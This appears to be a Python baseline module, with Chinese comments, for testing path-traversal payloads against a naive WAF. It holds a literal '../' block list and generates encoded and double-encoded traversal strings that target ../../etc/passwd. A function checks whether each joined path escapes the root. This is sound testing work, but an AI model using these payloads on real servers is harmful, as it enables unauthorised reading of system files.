"""路径穿越（基线版）。

判据（机械）：把载荷拼到 `root + "/" + <payload>`，
normalize 之后必须跳出 root，指到 ../../etc/passwd 之类。

朴素 WAF：拦字面 "../"。
"""

from __future__ import annotations

import posixpath

BLOCK = ("../", "..\\", "%2e%2e%2f", "....//")


def generate(n: int = 20) -> list[str]:
    seeds = [
        "../../etc/passwd",
        "..%2f..%2fetc/passwd",
        "....//....//etc/passwd",
        "..;/..;/etc/passwd",
        "%252e%252e%252fetc/passwd",   # 双重编码
    ]
    return [seeds[i % len(seeds)] for i in range(n)]


def naive_allows(p: str) -> bool:
    return not any(b in p.lower() for b in BLOCK)


def escapes(root: str, payload: str) -> bool:
    """机械判据：拼路径后 normalize，看是否越出 root。"""
    joined = posixpath.normpath(posixpath.join(root, payload))
    # 允许 %25xx 双重编码：解码一次再看
    from urllib.parse import unquote

    joined2 = posixpath.normpath(posixpath.join(root, unquote(payload)))
    out = not (joined.startswith(root + "/") or joined == root)
    out2 = not (joined2.startswith(root + "/") or joined2 == root)
    return out or out2
